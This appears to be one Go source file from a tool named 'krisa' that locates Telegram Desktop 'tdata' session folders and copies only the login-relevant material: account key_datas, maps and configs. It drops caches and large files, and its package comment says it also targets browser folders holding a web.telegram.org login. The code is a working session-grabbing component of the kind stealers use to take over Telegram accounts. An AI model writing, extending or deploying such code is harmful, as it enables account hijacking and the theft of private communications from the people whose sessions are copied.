// Package collect снимает локальные следы сессии: light-копию tdata и только
// те каталоги браузеров, где лежит вход web.telegram.org.
package collect

import (
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"time"

	"krisa/internal/platform"
)

// Stats — счётчики копирования. Ошибки по отдельным файлам не фатальны.
type Stats struct {
	Files   int
	Bytes   int64
	Skipped int
}

// Кэши и служебные файлы, не нужные для входа.
var skipNames = map[string]bool{
	"cache":        true,
	"media_cache":  true,
	"emoji":        true,
	"audio_cache":  true,
	"dictionaries": true,
	"fonts":        true,
	"log.txt":      true,
}

// Каталоги аккаунта, которые берутся целиком, без порога 64 КиБ.
var accountKeep = map[string]bool{
	"configs":   true,
	"maps":      true,
	"key_datas": true,
}

const lightLimit = 64 << 10

// FindTData возвращает кандидатов: явный путь (или его tdata) и штатные места ОС.
func FindTData(explicit string) []string {
	if explicit != "" {
		p := strings.TrimRight(explicit, `/\`)
		if platform.HasKeys(filepath.Join(p, "tdata")) {
			p = filepath.Join(p, "tdata")
		}
		return []string{p}
	}
	return platform.Dedup(platform.Current().TDataPaths())
}

// isLightDrop решает, выбросить ли объект из каталога аккаунта.
func isLightDrop(rel string, d fs.DirEntry) bool {
	parts := strings.Split(filepath.ToSlash(rel), "/")
	if len(parts) < 2 || len(parts[0]) != 16 || !isHex(parts[0]) {
		return false
	}
	if accountKeep[parts[1]] {
		return false
	}
	fi, err := d.Info()
	return err == nil && fi.Size() > lightLimit
}

// CopyTree копирует tdata, оставляя только то, что нужно для входа.
func CopyTree(src, dst string) (Stats, error) {
	var st Stats
	if err := os.MkdirAll(dst, 0o700); err != nil {
		return st, err
	}
	root := platform.LongPath(src)
	err := filepath.WalkDir(root, func(path string, d fs.DirEntry, walkErr error) error {
		if walkErr != nil {
			st.Skipped++
			return nil
		}
		rel, rerr := filepath.Rel(root, path)
		if rerr != nil || rel == "." {
			return nil
		}
		if skipNames[d.Name()] {
			if d.IsDir() {
				return fs.SkipDir
			}
			return nil
		}
		if isLightDrop(rel, d) {
			if d.IsDir() {
				return fs.SkipDir
			}
			return nil
		}
		target := filepath.Join(dst, rel)
		if d.IsDir() {
			return os.MkdirAll(target, 0o700)
		}
		if !d.Type().IsRegular() {
			return nil
		}
		if err := copyFileRetry(path, target); err != nil {
			st.Skipped++
			return nil
		}
		if fi, err := os.Stat(target); err == nil {
			st.Files++
			st.Bytes += fi.Size()
		}
		return nil
	})
	return st, err
}

func copyFileRetry(src, dst string) error {
	var err error
	for i := 0; i < 4; i++ {
		if i > 0 {
			time.Sleep(time.Duration(i) * 150 * time.Millisecond)
		}
		err = copyFile(src, dst)
		if err == nil {
			return nil
		}
		os.Remove(dst)
	}
	return err
}

func copyFile(src, dst string) error {
	in, err := os.Open(platform.LongPath(src))
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.OpenFile(platform.LongPath(dst), os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0o600)
	if err != nil {
		return err
	}
	_, cerr := io.Copy(out, in)
	serr := out.Sync()
	clerr := out.Close()
	switch {
	case cerr != nil:
		return cerr
	case serr != nil:
		return serr
	default:
		return clerr
	}
}

func isHex(s string) bool {
	for _, r := range s {
		if !((r >= '0' && r <= '9') || (r >= 'a' && r <= 'f') || (r >= 'A' && r <= 'F')) {
			return false
		}
	}
	return true
}
